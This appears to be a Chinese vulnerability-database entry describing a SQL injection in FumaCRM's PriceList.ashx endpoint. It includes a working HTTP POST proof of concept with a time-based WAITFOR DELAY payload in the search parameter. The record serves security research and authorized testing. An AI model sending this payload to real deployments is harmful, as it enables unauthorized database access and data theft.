---
title: 孚盟云 CRM /m/Dingding/Ajax/PriceList.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/VScxNAL_bX7uP8g2oDdU6ohH_fJejMyuVjq6N8e4YZU0TkjDSzCbQQkfDaMDbW119UE_6xUUrx1HTpNbOi_rN3Q1T2GNS7uUmj4ONarTgegm2tRhOvpd
references:
- https://mrxn.net/jswz/fumacrm-Dingding-PriceList-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5
- https://www.ddpoc.com/DVB-2024-6003.html
- https://cn-sec.com/archives/3251615.html
- https://blog.csdn.net/m0_46381222/article/details/143215413
---

# 孚盟云 CRM /m/Dingding/Ajax/PriceList.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VScxNAL_bX7uP8g2oDdU6ohH_fJejMyuVjq6N8e4YZU0TkjDSzCbQQkfDaMDbW119UE_6xUUrx1HTpNbOi_rN3Q1T2GNS7uUmj4ONarTgegm2tRhOvpd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

孚盟云CRM（FumaCRM）是上海孚盟软件有限公司推出的一款面向外贸企业的客户关系管理系统，提供客户管理、销售管理、邮件营销、订单管理等核心功能，广泛应用于外贸、制造、商贸等行业。孚盟云CRM的 /m/Dingding/Ajax/PriceList.ashx 接口存在SQL注入漏洞，攻击者可通过 CQNo 参数构造恶意SQL语句，获取数据库敏感信息。

## PoC

```http
POST /m/Dingding/Ajax/PriceList.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36

method=moreLoad&num=1&pageSize=20&name=&sort=&FilterType=[OwnerID_1%27]&search=%27%3BWAITFOR%20DELAY%20%270:0:2%27--
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-ajax-pricelist-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-ajax-pricelist-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/fumacrm-Dingding-PriceList-sqli.html
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5
- https://www.ddpoc.com/DVB-2024-6003.html
- https://cn-sec.com/archives/3251615.html
- https://blog.csdn.net/m0_46381222/article/details/143215413
